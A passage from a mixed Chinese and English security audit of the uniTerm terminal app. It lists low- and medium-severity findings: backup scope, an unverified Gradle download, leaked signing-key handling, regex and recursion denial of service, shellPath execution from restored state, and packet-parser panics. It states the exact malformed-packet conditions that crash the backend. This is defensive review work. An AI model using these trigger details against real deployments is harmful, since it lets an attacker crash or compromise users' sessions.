- **修复后验证**：`（打包配置改动：跑一次 `wails3 build` 或对应 CI job）`；并确认 §0.2 对应加固未被削弱。

<a id="f-a5b82c8723"></a>
#### F-a5b82c8723 Android backup/data-extraction rules exclude only the vault key file, so session recordings and the connection store are uploaded to cloud backup and device tra

- **等级**：低（`low`） · **置信**：medium · **类别**：`backup-scope-expansion` · **来源步骤**：unit review
- **位置**：`build/android/app/src/main/res/xml/data_extraction_rules.xml:7`
- **二次核查**：已确认 · 证据 build/android/app/src/main/res/xml/data_extraction_rules.xml:7, :10; build/android/app/src/main/AndroidManifest.xml:28-30
- **攻击者**：Not the app's own user acting live: the reader is whatever holds the operating-system backup copy (the cloud-backup service under the operator's account, or a device that receives the transferred app data); the data is everything the Go backend writes under <getFilesDir()>/uniTerm.
- **到达路径**：`android:allowBackup="true"` with these rules (build/android/app/src/main/AndroidManifest.xml:28-30) -> the only exclusion in both files is the shared-prefs file `wails_secure.xml` (data_extraction_rules.xml:7 and :10, backup_rules.xml:6) -> the backend data dir is `<getFilesDir()>/uniTerm` (backend/store/bootstrap_android.go:19), i.e. the `file` domain, and holds `records/session.cast` terminal recordings (referenced as `<dataDir>/records/session.cast` in backend/serverpolicy/confine_test.go:31) plus `connections.json` -> Android includes every domain that is not excluded in cloud backup and in device-to-device transfer.
- **缺失的控制**：No exclusion (or `getNoBackupFilesDir`) for the data directory that holds the secret-bearing stores; the rules narrow the export to the one file whose loss is a functional problem and say nothing about the data that file protects or about session recordings.
- **影响**：Typewritten secrets in a terminal recording (asset A4) and the host/user inventory in the connection store leave the device into a backup copy whose retention the app does not control, and the app's own deletion of a session or connection does not reach that copy.
- **前置条件**：android:allowBackup="true" (the default in this manifest) with a signed-in cloud backup or a device-to-device transfer.
- **影响面**：own
- **修复方向**：Add `<exclude domain="file" path="uniTerm"/>` (and the equivalent `database`/`sharedpref` entries for other store locations) under both `<cloud-backup>` and `<device-transfer>`, or move the secret-bearing stores into `context.getNoBackupFilesDir()`; keep the existing `wails_secure.xml` exclusion.
- **核查理由**：Both rule files exclude only the single shared-prefs file, and their comments give a functional reason for that one exclusion (non-exportable Keystore key), not for the backend data directory that holds the plaintext recordings and the connection store; Android backs up every domain not excluded.
- **修复后验证**：`（打包配置改动：跑一次 `wails3 build` 或对应 CI job）`；并确认 §0.2 对应加固未被削弱。

<a id="f-4fc1750143"></a>
#### F-4fc1750143 Gradle wrapper distribution is downloaded without a checksum, so the build toolchain is unverified

- **等级**：低（`low`） · **置信**：high · **类别**：`missing-integrity-check` · **来源步骤**：unit review
- **位置**：`build/android/gradle/wrapper/gradle-wrapper.properties:3`
- **二次核查**：已确认 · 证据 build/android/gradle/wrapper/gradle-wrapper.properties:3
- **攻击者**：A party that can serve or redirect the Gradle distribution to the build host: a compromised mirror or CDN, or a network attacker behind a proxy CA the build host trusts.
- **到达路径**：`distributionUrl=https://services.gradle.org/distributions/gradle-9.2.1-bin.zip` (line 3) -> `gradlew` (build/android/gradlew:213) downloads that zip for `gradle-wrapper.jar` -> because `distributionSha256Sum` is absent from this file and no `--gradle-distribution-sha256-sum` is passed, the only integrity guarantee is the zip's own validity -> the Gradle launcher and daemon extracted from it run as the build tool for every Android artifact.
- **缺失的控制**：The wrapper's `distributionSha256Sum` property (Gradle's built-in verification) is not set, and no other hash or signature is checked before the distribution is executed.
- **影响**：Arbitrary code runs with the build user's permissions on the machine that produces the shipped Android artifacts, in the same job that touches the release inputs.
- **前置条件**：the attacker can serve or redirect the Gradle distribution over the trusted HTTPS channel used by the build host
- **影响面**：other-users
- **修复方向**：Add `distributionSha256Sum=<sha256 of gradle-9.2.1-bin.zip>` next to `distributionUrl` in this file.
- **核查理由**：The properties file pins only the URL (line 3) and sets no distributionSha256Sum, and build/android/gradlew verifies nothing beyond a valid zip, so the toolchain that builds the shipped APK is the one build input with no integrity check; the preconditions are strong, which keeps it low.
- **修复后验证**：`（打包配置改动：跑一次 `wails3 build` 或对应 CI job）`；并确认 §0.2 对应加固未被削弱。

<a id="f-68f777648a"></a>
#### F-68f777648a The documented CI recipe writes the release signing private key to `key.hex` in the working directory and never removes it

- **等级**：低（`low`） · **置信**：high · **类别**：`cleartext-storage-of-key` · **来源步骤**：unit review
- **位置**：`build/signcmd/main.go:9`
- **二次核查**：已确认 · 证据 build/signcmd/main.go:9
- **攻击者**：Any later step or local process on the machine that signs the release, and any accidental commit: the file lands in the working tree with the process umask (normally 0644) and nothing deletes it.
- **到达路径**：usage comment (build/signcmd/main.go:9-10) tells the operator/CI to run `printf '%s' "$UPDATE_SIGNING_PRIVATE_KEY" > key.hex` -> `run()` reads that file (build/signcmd/main.go:48) and writes only the signature (line 64) -> no removal, no zeroing, and `key.hex` is not in .gitignore (only `build/release-signing.key` is, .gitignore:31) -> the ed25519 private key that signs `checksums.txt` persists in the checkout.
- **缺失的控制**：The documented example does not create the key file with owner-only permissions, does not delete it on exit, and names a path the repository does not ignore; the workflow that actually signs uses `mktemp` plus a `trap 'rm -f'` (.github/workflows/build.yml:472-474), so only the in-file example is unsafe.
- **影响**：Disclosure of the release signing key produces a `checksums.txt.sig` that every installed uniTerm accepts, so the update channel's ed25519 trust chain (asset A7) collapses and a signed malicious release installs.
- **前置条件**：the operator follows the in-file example and the checkout (or the working directory) is later committed, uploaded or read by another party
- **影响面**：other-users
- **修复方向**：Change the example to `KEY_FILE=$(mktemp); chmod 600 "$KEY_FILE"; trap 'rm -f "$KEY_FILE"' EXIT; printf '%s' "$UPDATE_SIGNING_PRIVATE_KEY" > "$KEY_FILE"` and use `-key "$KEY_FILE"`, matching the workflow.
- **核查理由**：The example at build/signcmd/main.go:9-10 writes the raw key to key.hex in the working tree with no cleanup and no owner-only mode, and key.hex matches no .gitignore rule, so the documented path leaks where the ignored path does not; the shipped code and the actual workflow are safe (build.yml:472-475 uses mktemp plus a trap), so the fix is the example and one ignore line.
- **修复后验证**：`（打包配置改动：跑一次 `wails3 build` 或对应 CI job）`；并确认 §0.2 对应加固未被削弱。

### 模块：frontend/composables（7 条）

<a id="f-a294780cda"></a>
#### F-a294780cda Quadratic regex in the iTerm2 theme parser hangs the renderer on a crafted .itermcolors file

- **等级**：低（`low`） · **置信**：medium · **类别**：`quadratic-regular-expression` · **来源步骤**：unit review
- **位置**：`frontend/src/composables/itermcolorsParser.ts:57`
- **二次核查**：已确认 · 证据 frontend/src/composables/itermcolorsParser.ts:57
- **攻击者**：P4 file content: the author of an .itermcolors theme file that the operator imports through Settings → theme import; they control every byte of the XML.
- **到达路径**：attacker-authored XML -> CustomThemeEditor.vue:238 ReadFileBase64 (only the 64 MiB IPC cap of app_terminal.go:889 applies) -> parseItermColors (itermcolorsParser.ts:80) calls extractComponentColor for each of 20 keys -> blockRe at itermcolorsParser.ts:57 restarts the lazy `[\s\S]*?</dict>` scan at every occurrence of `<key>NAME</key><dict>` that has no `</dict>` after it; with k crafted occurrences in an n-byte file this is ~k·n character steps per key, 20 keys per import, on the renderer main thread. Inferred step: the JS regex engine's restart-at-each-anchor cost of a failing lazy quantifier.
- **缺失的控制**：No bound on the parse cost: no cap on the number or length of `<key><dict>` groups, no deadline or match cap, and a lazy `[\s\S]*?</dict>` behind a repeatable literal anchor makes the scan quadratic instead of linear.
- **影响**：The webview main thread blocks for minutes or effectively forever on a few-megabyte file (quadratic, not cancellable), so the whole app stops responding and the operator must kill it, losing unsaved session state; no confidentiality or integrity gain.
- **前置条件**：the operator imports the crafted file; nothing smaller than the 64 MiB read cap limits its size.
- **影响面**：own
- **修复方向**：Make the scan single-pass: run a /g regex such as `<key>([^<]*)</key>\s*<dict>([^<]*)</dict>` (or split on `</dict>`) once, index the results by key name, and reject inputs over a small fixed size (e.g. 1 MiB) before parsing.
- **核查理由**：extractComponentColor builds `<key>K</key>\s*<dict>([\s\S]*?)</dict>` per key (itermcolorsParser.ts:57) and parseItermColors runs it 20 times per import (line 80) with no match or cost bound, so a file whose blocks never close is quadratic work on the UI thread.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-7f0ed7efc3"></a>
#### X-7f0ed7efc3 Saved workspace layout tree is walked recursively with no depth or node bound

- **等级**：低（`low`） · **置信**：medium · **类别**：`uncontrolled-recursion` · **来源步骤**：cross-unit pass
- **位置**：`frontend/src/composables/savedWorkspace.ts:181`
- **二次核查**：待定 · 证据 frontend/src/composables/savedWorkspace.ts:40-56,262-273; backend/importer/sanitize.go:11-27
- **攻击者**：P4/P2: whoever authors a .utm export the operator imports, or a peer that supplies a connection store record; the layout travels inside a type "workspace" connection config.
- **到达路径**：imported/exported connection record -> SanitizeImported keeps workspaceMembers/workspaceLayout because it strips only the executable fields (backend/importer/sanitize.go, shape at backend/session/session.go:485-491) -> MergeImported stores it in connections.json (a default synced file, backend/sync/sync_config.go:41) -> operator opens the saved workspace -> pruneEmpty/collectSavedLeafIds/toRuntimeLayout recurse over the tree (frontend/src/composables/savedWorkspace.ts:268-273, 181-200) -> the resulting tree is rendered by RenderNode's hasPanel/getNodeKey and the template's self-recursion (frontend/src/components/RenderNode.vue:135-146) with no depth limit -> the webview overflows the JS stack. The inferred step is that a stack overflow is reachable at the depth such a record can carry.
- **缺失的控制**：No bound on the layout's depth or node count before the recursive walk, and no rejection of such a record at import or store merge.
- **影响**：The operator's renderer dies or freezes while it holds their live terminals and unsaved panel state; no disclosure, no code execution, and the attacker gains only the crash of the victim's own client.
- **前置条件**：The operator imports an attacker-authored export and opens the saved workspace; the record needs at least one self-contained local/wsl member so a panel connects before the layout is processed.
- **影响面**：own
- **修复方向**：In openSavedWorkspace, reject or flatten a saved layout whose depth exceeds a small bound (~32) or whose node count exceeds ~200 before calling toRuntimeLayout, and reject such a record when an imported or synced store is merged.
- **核查理由**：The recursion is genuinely unbounded in savedWorkspace.ts:40-55, but the deciding step is the maximum usable nesting depth a record can carry against the JS engine's stack — the store/import path decodes through Go's encoding/json depth limit (~10000) and pruneEmpty collapses single-child levels, so whether any reachable depth overflows is decided by code outside this repository; the finding itself marks that step inferred.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-1e3e15bb79"></a>
#### F-1e3e15bb79 Tab-snapshot restore launches an arbitrary shellPath from unvalidated on-disk state

- **等级**：低（`low`） · **置信**：medium · **类别**：`unvalidated-restored-state` · **来源步骤**：unit review
- **位置**：`frontend/src/composables/tabSnapshot.ts:157`
- **二次核查**：已确认 · 证据 frontend/src/composables/tabSnapshot.ts:157
- **攻击者**：A principal that can write `local_state.json` in the operator's data directory — an unprivileged local process (P6), or a backup/sync/restore that lands that file — plus the operator clicking the startup prompt. The renderer (S11) can also plant one.
- **到达路径**：local_state.json (backend/store/local_state_store.go:84 keeps `lastTabsSnapshot` as opaque, non-secret-tagged JSON, so the field is not encrypted) -> `localStateStore.state.lastTabsSnapshot` read at tabSnapshot.ts:103 -> operator confirms only a tab COUNT at tabSnapshot.ts:106 (the entries are never shown) -> `restoreTabsSnapshot` at tabSnapshot.ts:113 -> self-contained entry rebuilt with `shellPath: entry.shellPath` at tabSnapshot.ts:157 (the workspace branch at tabSnapshot.ts:132 passes `entry.members` to openSavedWorkspace, whose self-contained members carry type+shellPath with no type restriction) -> `deps.connectTerminal` (App.vue:1097) -> backend local session spawned from the supplied ShellPath (no allowlist; session.NewLocalSession.Connect takes ConnectionConfig{ShellPath}).
- **缺失的控制**：restoreTabsSnapshot validates only `entry.type` (and only in the non-workspace branch); `shellPath`, workspace member types and the member `connectionId: ''` case are passed through untouched, and the confirmation gate discloses a count instead of the entries being approved.
- **影响**：A file a less-trusted writer can modify becomes arbitrary local program execution in the operator's session at app start, approved through a dialog that says only 'reopen N tabs'; it also gives a persist-across-restart launch vector independent of the connection store.
- **前置条件**：write access to the operator's data directory (or a restored/synced backup of local_state.json), restoreTabsPrompt left at its default true, and the operator confirming the startup prompt
- **影响面**：own
- **修复方向**：In restoreTabsSnapshot, drop or replace any `shellPath`/member `shellPath` that is not in the backend's `GetAvailableShells()` list (fall back to the default shell), restrict workspace member types the same way as line 148, and list the entries (name + type) in the confirm dialog instead of the bare count.
- **核查理由**：restoreTabsSnapshot passes entry.shellPath straight to deps.connectTerminal -> CreateSession -> LocalSession.Connect, which execs config.ShellPath with no allowlist or grant check, and the workspace branch does the same for member shellPath (savedWorkspace.ts:234); the rest of the backend treats local-state values that lead to exec as untrusted (app_file_transfer.go:683-708 allows only a bare program name for externalEditor), so this path is missing the same guard.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-251a1a8353"></a>
#### F-251a1a8353 SQL query history persists indefinitely in localStorage, readable by any origin script after the session ends

- **等级**：低（`low`） · **置信**：medium · **类别**：`sensitive-data-in-browser-storage` · **来源步骤**：unit review
- **位置**：`frontend/src/composables/useDbSqlHistory.ts:31`
- **二次核查**：已确认 · 证据 frontend/src/composables/useDbSqlHistory.ts:31
- **攻击者**：A later user of the same browser profile on a web-server deployment (or any script of the same origin), who enumerates localStorage keys.
- **到达路径**：operator executes DDL/DML that routinely contains credentials -> `pushSqlHistory` writes the raw SQL text to `localStorage['uniterm.db.sqlHistory.' + sessionId]` at useDbSqlHistory.ts:31 -> no expiry, and no clear on session close, credential-store lock, logout or account switch (the only writer/reader pair is lines 13 and 31) -> `loadSqlHistory` at useDbSqlHistory.ts:13 reads it back, and `Object.keys(localStorage)` exposes every key to any script of that origin.
- **缺失的控制**：No retention bound and no invalidation on session teardown/identity change: the record is scoped to a session id but stored in origin-wide storage that outlives the session and the account.
- **影响**：Query text that frequently embeds passwords, keys or dumped rows from one principal's database session is disclosed to a different principal using the same browser profile.
- **前置条件**：the local browser/webview profile is later used by someone else (or a same-origin script runs), and the operator executed statements containing secrets
- **影响面**：own
- **修复方向**：Clear the key on session close/lock and on credential-store lock (a `clearSqlHistory(sessionId)` call from the session teardown path), keep it in memory for the session, and cap retention with an explicit user opt-in before anything is persisted.
- **核查理由**：pushSqlHistory writes the raw SQL to localStorage at line 31 and nothing ever removes or expires the key, so the text stays readable after the session ends; the value is the operator's own session content, hence low, but in the -tags server build a shared browser profile makes it another gateway user's data.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-a201029759"></a>
#### F-a201029759 Download overwrite prompt compares remote names case- and normalization-sensitively, so a clash is missed

- **等级**：低（`low`） · **置信**：medium · **类别**：`filename-normalization` · **来源步骤**：unit review
- **位置**：`frontend/src/composables/useFilePanel.ts:689`
- **二次核查**：已确认 · 证据 frontend/src/composables/useFilePanel.ts:689
- **攻击者**：A hostile or compromised remote server (P1) that chooses listing names, against an operator downloading into a folder that already holds a similarly named file.
- **到达路径**：remote listing name (e.g. `README.TXT`, or `report.pdf.`) -> `isSafeDownloadName` at useFilePanel.ts:698 accepts it (it rejects only separators, NUL, `.`/`..` and a colon at index 1, and never normalizes case or trailing dots/spaces) -> clash detection compares exact strings at useFilePanel.ts:689 and 703 -> the name is written through `ops.get`/`SftpGet` at useFilePanel.ts:709 to `dir + '/' + resolvedName` (line 708) -> on a case-insensitive or trailing-dot-stripping local filesystem (Windows, macOS) the write lands on the existing file.
- **缺失的控制**：The conflict prompt keys on the raw remote string instead of the name the local filesystem will actually resolve, so no overwrite is reported; `createSendToOther` (useFilePanel.ts:297-315) has the same comparison.
- **影响**：A remote server silently replaces a local file the user was never asked about, defeating the only control that guards overwrite-on-download.
- **前置条件**：a case-insensitive or trailing-dot-stripping local filesystem (Windows, macOS), a similarly named file already in the chosen directory, and the operator downloading the item
- **影响面**：own
- **修复方向**：Normalize names once before comparing and writing (NFKC, lower-case on case-insensitive platforms, strip trailing dots and spaces) and use that normalized name both for the clash set and for the destination path passed to `ops.get`.
- **核查理由**：clashes is computed with fileNames.filter(n => targetNames.includes(n)) at line 689 (and resolveConflicts at line 420 of the same shape), so 'README.TXT' is not seen as clashing with the existing 'readme.txt' and the write at line 708 lands on the existing file.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-44e5e0d9ae"></a>
#### X-44e5e0d9ae Shared SFTP listing helper applies a result to whichever session is current, because its version guard is never advanced by a session change

- **等级**：低（`low`） · **置信**：high · **类别**：`stale-result-application` · **来源步骤**：cross-unit pass
- **位置**：`frontend/src/composables/useFilePanel.ts:997`
- **二次核查**：已确认 · 证据 frontend/src/composables/useFilePanel.ts:988-1000 (and onCancelLoad at :1041-1043), caller frontend/src/components/FileSidebar.vue:250,327-328,674-698
- **攻击者**：A remote SFTP server (P1) that answers slowly, against an operator who switches the pane's connection while a listing is in flight.
- **到达路径**：loadDir captures the session id at entry (useFilePanel.ts:997) and accepts its result when `v === version` -> nothing bumps `version` when the sid provider changes (useFilePanel.ts:1000, and FileSidebar.vue:558 / FileTabContent.vue:270 supply reactive sids) -> files/cwd of the previous connection are stored as the new connection's listing -> later copy, download, rename and delete operations resolve those names against the new session id.
- **缺失的控制**：A session-identity check (or a version bump on sid change) in loadDir, so a result is applied only to the session it was requested for.
- **影响**：The operator sees connection A's remote directory under connection B and then acts on names from the wrong host; the same helper is the root cause of the stale-listing defect already reported for FileSidebar.vue.
- **前置条件**：A listing for session A still in flight (the sidebar allows a 20 s list timeout, so a hostile A can hold it open), the operator switching to another panel/connection that has a cached listing, then acting on a row of the stale listing.
- **影响面**：other-users
- **修复方向**：Capture `const id = opts.sid()` and additionally require `id === opts.sid()` before applying the result (and clear `version` in an effect that watches the sid), so a result is discarded when the window's session changed.
- **核查理由**：loadDir captures opts.sid() once and applies its result when its own private `version` is unchanged, and nothing bumps `version` on a sid change (only a new loadDir or onCancelLoad does). FileSidebar's sid watch returns early through restoreCache() without any load, and the file ops resolve sid() at call time, so A's names/cwd act on B.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-eeb2f52d1e"></a>
#### F-eeb2f52d1e A late AI reply forces the suggestion selection onto the model's command

- **等级**：低（`low`） · **置信**：medium · **类别**：`ui-selection-hijack` · **来源步骤**：unit review
- **位置**：`frontend/src/composables/useSuggestions.ts:369`
- **二次核查**：已确认 · 证据 frontend/src/composables/useSuggestions.ts:369
- **攻击者**：The configured AI model provider (P3), which controls the streamed answer text and its timing; the operator's own terminal input is what starts the request.
- **到达路径**：model text arrives as chunks in useSuggestions.ts:355-357 -> trimmed into `cleaned` (useSuggestions.ts:359) -> pushed as an `ai-result` item into the live `state.value.items` (useSuggestions.ts:361-368) -> `state.value.selectedIndex = finalItems.length - 1` moves the highlight onto that item (useSuggestions.ts:369) -> `getSelectedItem()` returns it (useSuggestions.ts:443-446) -> the accept handler in BaseTerminal.vue:933 inserts `item.value` into the terminal line (inferred step: that handler is given the selected item and the operator's accept key).
- **缺失的控制**：Nothing ties the asynchronous reply to the popup state it was requested for: the result is written into whatever list is current (a list rebuilt by a later `updateSuggestions` call after the operator moved on) and then overwrites `selectedIndex`, so the model chooses the highlight the operator's next accept key acts on instead of leaving the operator's choice alone.
- **影响**：A command the operator never chose, chosen by the model provider, is placed on the terminal line and run with the operator's authority in the focused session (A3, A5), instead of the history entry the operator had highlighted.
- **前置条件**：The operator presses the accept key after the reply lands, and had navigated the popup while the request was pending (state.loading makes updateSuggestions return early, so the 'rebuilt list' step of the path does not occur).
- **影响面**：own
- **修复方向**：Do not move `selectedIndex` when an AI result arrives, and drop a reply whose originating input token no longer matches the current suggestion request (capture the token in `generateAISuggestion` and compare before writing to `state.value.items`).
- **核查理由**：Nothing binds the async reply to the popup state it was requested for (:355-369), so it does overwrite selectedIndex; the gain is small because the operator explicitly requested the completion, the accepted text only lands on the visible prompt line, and running it needs a further Enter once the popup has closed.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/packetcap（6 条）

<a id="x-fbedf58863"></a>
#### X-fbedf58863 The in-process packet capture path decodes frames with no panic recovery, so one malformed frame kills the backend

- **等级**：中（`medium`） · **置信**：high · **类别**：`unhandled-panic` · **来源步骤**：cross-unit pass
- **位置**：`backend/packetcap/capture_unix.go:21`
- **二次核查**：已确认 · 证据 backend/packetcap/capture_unix.go:21, backend/packetcap/parse.go:126
- **攻击者**：P1, a host whose traffic reaches the captured interface, or the SSH host of a remote capture: it controls the bytes of every frame the pipeline decodes
- **到达路径**：attacker frame on the wire -> platformCapturePackets calls ParseFrame inside the capture callback (capture_unix.go:21, capture_windows.go:35) with no defer/recover -> parseIPv4 slices frame[base+ihl:base+total] with total < ihl (parse.go:126) or the DHCP decoder slices payload[108:236] behind a len>=172 guard (decode.go:493-497) -> the panic reaches the GUI goroutine and ends the backend process, while worker.go:157-163 and daemon_linux.go:123-132 do recover on the same call
- **缺失的控制**：The recover that the worker and Linux daemon callbacks have, on the root in-process callback used when the app runs elevated (macOS/Linux root and Windows elevated)
- **影响**：A single crafted packet ends the whole uniTerm backend and every open session in it (A8), giving an on-path or remote-capture host a one-packet kill
- **前置条件**：The operator has a packet capture running on a capturing interface in the elevated in-process path (root on Unix, elevated on Windows) or over a remote capture.
- **影响面**：own
- **修复方向**：Wrap the ParseFrame call in platformCapturePackets (both platform files) in a defer/recover like worker.go:157-163, and keep the recover in one shared helper so new entry points inherit it
- **核查理由**：The root/elevated callbacks call ParseFrame with no defer/recover (capture_unix.go:20-24, capture_windows.go:31-35, also daemon_darwin.go:144-151 and remote_capture.go:180), and ParseFrame panics on attacker bytes: parseIPv4 slices frame[base+ihl:base+total] when total < ihl (parse.go:126) and decodeDHCP slices payload[108:236] behind a len >= 172 guard (decode.go:493-497); the same call is recovered in worker.go:157-163 and daemon_linux.go:123-132, so the control exists but is missing here and an unrecovered panic kills the process.
- **修复后验证**：`go test ./backend/packetcap/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-d19df25af6"></a>
#### F-d19df25af6 DHCP decode slices a fixed field out of a shorter payload, panicking the backend on one crafted UDP packet

- **等级**：中（`medium`） · **置信**：high · **类别**：`out-of-bounds-read` · **来源步骤**：unit review
- **位置**：`backend/packetcap/decode.go:495`
- **二次核查**：已确认 · 证据 backend/packetcap/decode.go:495
- **攻击者**：P1 remote endpoint / any host whose packets reach the captured interface (or the host a remote capture runs on): the bytes of a single UDP datagram to port 67 or 68
- **到达路径**：captured frame bytes -> backend/packetcap/remote_capture.go:180 ParseFrame (also capture_unix.go:21 when euid==0, capture_windows.go:32 when elevated) -> backend/packetcap/parse.go:48 p.decode(frame) -> backend/packetcap/decode.go:364 decodeUDP -> decode.go:411 appLayer (dport 67/68) -> decode.go:435 decodeDHCP -> decode.go:495 `if len(payload) >= 172` guards decode.go:497 `dhcpStr(payload[108:236])`, which needs 236 bytes
- **缺失的控制**：The guard at decode.go:495 checks 172 bytes while the second slice reaches offset 236; every other field in decodeDHCP is guarded by the exact length it reads (e.g. decode.go:487 `len(payload) >= 44` for payload[28:44], decode.go:500 for payload[236:240]).
- **影响**：A UDP datagram to port 67/68 with a payload of 172-235 bytes makes the decoder panic with a slice-bounds error. No frame of the packet is recovered on the remote-capture path (remote_capture.go:180) or on the in-process root/elevated path (capture_unix.go:21, capture_windows.go:32), so the panic in the capture goroutine terminates the whole uniTerm backend, which holds the credential vault, live terminal sessions and every open connection; on macOS it kills the resident root capture helper (daemon_darwin.go:145) and forces a new administrator prompt.
- **前置条件**：An active capture on a path without a recover (remote capture, or in-process capture as root/elevated) and one UDP payload of 172-235 bytes to port 67 or 68.
- **影响面**：other-users
- **修复方向**：Guard each fixed field by the length it reads: at decode.go:495 require `len(payload) >= 236` for the boot-file name (or clamp it, e.g. `dhcpStr(payload[108:min(236, len(payload))])`), keeping the 172-byte check only for the host-name field.
- **核查理由**：decodeDHCP guards the block with len(payload) >= 172 but then slices payload[108:236] (decode.go:495,497), every other field in the function is guarded by its exact length, and ParseFrame runs inside the goroutine started at engine.go:62 with no recover while the two sibling paths do recover.
- **修复后验证**：`go test ./backend/packetcap/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-051225eff2"></a>
#### F-051225eff2 IPv4 total-length field smaller than the IHL makes ParseFrame slice out of range and kills the backend process

- **等级**：中（`medium`） · **置信**：high · **类别**：`denial-of-service` · **来源步骤**：unit review
- **位置**：`backend/packetcap/parse.go:126`
- **二次核查**：已确认 · 证据 backend/packetcap/parse.go:126
- **攻击者**：P1, the remote host the operator captures from over SSH (it controls every byte of the pcap stream on stdout), and any host whose frames cross a captured interface while the app captures in-process as root/elevated.
- **到达路径**：remote host's stdout pcap frame -> remote_capture.go:173 io.ReadFull into buf -> remote_capture.go:180 ParseFrame(buf, ts) with no recover -> parse.go:109/112 version and IHL checks pass -> parse.go:116 total is read verbatim from frame[base+2:base+4] (0..19 is accepted) -> parse.go:126 frame[base+ihl:base+total] panics because the low bound exceeds the high bound; the goroutine started at engine.go:62 has no recover (only worker.go:160 and daemon_linux.go:128 recover), so the panic terminates the whole Wails backend process. The same call runs unprotected in-process at capture_unix.go:21 and capture_windows.go:32.
- **缺失的控制**：The clamp at parse.go:117 only bounds total from above (total > 0 && base+total > len(frame)); nothing requires total >= ihl, so the slice at parse.go:126 has low > high.
- **影响**：One malformed frame stops the entire backend process: all live terminals, sessions and running captures are lost (A8), and no packet is needed beyond the 16-byte pcap record header plus the crafted IPv4 header.
- **前置条件**：An active capture on a path without a recover (remote capture via engine.go:62, or in-process capture as root/elevated at capture_unix.go:21 / capture_windows.go:32) and one frame whose IPv4 total length is below its IHL.
- **影响面**：other-users
- **修复方向**：Treat a total length below the header length as malformed before slicing: add `if total < ihl { return nil }` after parse.go:119 (or slice with explicit min/max bounds), so the parser never builds a slice whose low bound exceeds its high bound.
- **核查理由**：parse.go:117 only clamps total from above, so a total of 0-19 with a valid IHL of 20 or more reaches parse.go:126 with low > high and panics; no recover exists in the engine goroutine, in capture_unix.go or in capture_windows.go, so the panic kills the backend rather than one capture.
- **修复后验证**：`go test ./backend/packetcap/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-e760864795"></a>
#### F-e760864795 Remote pcap record length is bounded only by a value the same remote stream supplies, so one record header allocates up to 4 GiB

- **等级**：中（`medium`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/packetcap/remote_capture.go:169`
- **二次核查**：已确认 · 证据 backend/packetcap/remote_capture.go:170
- **攻击者**：P1, the remote Linux/macOS host the operator runs remote capture against over SSH; it writes the whole pcap stream (global header and every record header) on stdout.
- **到达路径**：remote host writes a pcap global header with snaplen = 0 -> remote_capture.go:144 snaplen := bo.Uint32(gh[16:20]) -> remote_capture.go:165 the guard `incl == 0 || (snaplen != 0 && incl > snaplen*2)` is skipped because snaplen is 0 (and for large snaplen the `snaplen*2` product wraps) -> remote_capture.go:169-170 prev = make([]byte, int(incl)) with incl up to 0xFFFFFFFF.
- **缺失的控制**：No absolute maximum for incl: the only sanity check compares two values that both come from the untrusted stream and is disabled when snaplen is 0, so the allocation size is chosen by the remote endpoint.
- **影响**：Unbounded memory growth of the single local backend process (A8) from a 16-byte record header; Go's out-of-memory condition is a fatal runtime error that no recover can catch, so the whole app with its live sessions dies.
- **前置条件**：A remote capture against that host, a global header with snaplen 0 (which disables the only sanity guard) and a record header with a large incl value.
- **影响面**：other-users
- **修复方向**：Reject a record whose incl exceeds a fixed ceiling before allocating (for example `if incl == 0 || incl > 65536 { return fmt.Errorf("remote pcap record too large: %d", incl) }` at remote_capture.go:165) instead of comparing against the remote-supplied snaplen.
- **核查理由**：remote_capture.go:165 skips a record only when incl == 0 or snaplen != 0 && incl > snaplen*2, so snaplen 0 disables the check and incl up to 0xFFFFFFFF reaches the make() at remote_capture.go:170; there is no absolute ceiling and both compared values come from the same untrusted stream.
- **修复后验证**：`go test ./backend/packetcap/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-b91093c923"></a>
#### F-b91093c923 macOS elevated capture daemon decodes frames without the panic guard its Linux and Windows siblings have

- **等级**：低（`low`） · **置信**：high · **类别**：`missing-error-containment` · **来源步骤**：unit review
- **位置**：`backend/packetcap/daemon_darwin.go:145`
- **二次核查**：已确认 · 证据 backend/packetcap/daemon_darwin.go:145
- **攻击者**：P1 remote endpoint / any host whose packets reach the captured interface: the bytes of a captured frame
- **到达路径**：frame bytes -> backend/packetcap/capture_darwin.go:167 onPacket -> backend/packetcap/daemon_darwin.go:145 ParseFrame inside the root daemon goroutine, with no recover -> an uncaught panic in the root helper
- **缺失的控制**：The frame callback at daemon_darwin.go:144-152 has no `defer recover()`, while the same callback on Linux has one (daemon_linux.go:127-132) and the Windows worker has one (worker.go:158-165).
- **影响**：Any decoder panic (including the one at decode.go:495) kills the resident root helper process, ends the capture session, and makes the next capture re-prompt for the administrator password; the guard is the only thing that contains such a panic on this platform.
- **前置条件**：Operator runs a packet capture on macOS, and the attacker can place a frame on the captured interface that makes ParseFrame panic (decode.go:497 slices payload[108:236] under a len >= 172 guard, so a 172-235 byte UDP payload for port 67/68 panics)
- **影响面**：own
- **修复方向**：Wrap the body of the frame callback at daemon_darwin.go:144 in the same `defer func(){ if r := recover(); r != nil { ... } }()` used at daemon_linux.go:127.
- **核查理由**：daemon_darwin.go:144-152 calls ParseFrame inside the root daemon goroutine with no defer recover, and the reachable out-of-range slice at decode.go:497 under the contradicting comment at decode.go:13-14 makes that missing guard the only containment on this platform.
- **修复后验证**：`go test ./backend/packetcap/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-3eca87f6c1"></a>
#### F-3eca87f6c1 macOS capture daemon channel is a predictable /tmp unix socket whose first connector is accepted as the elevated daemon
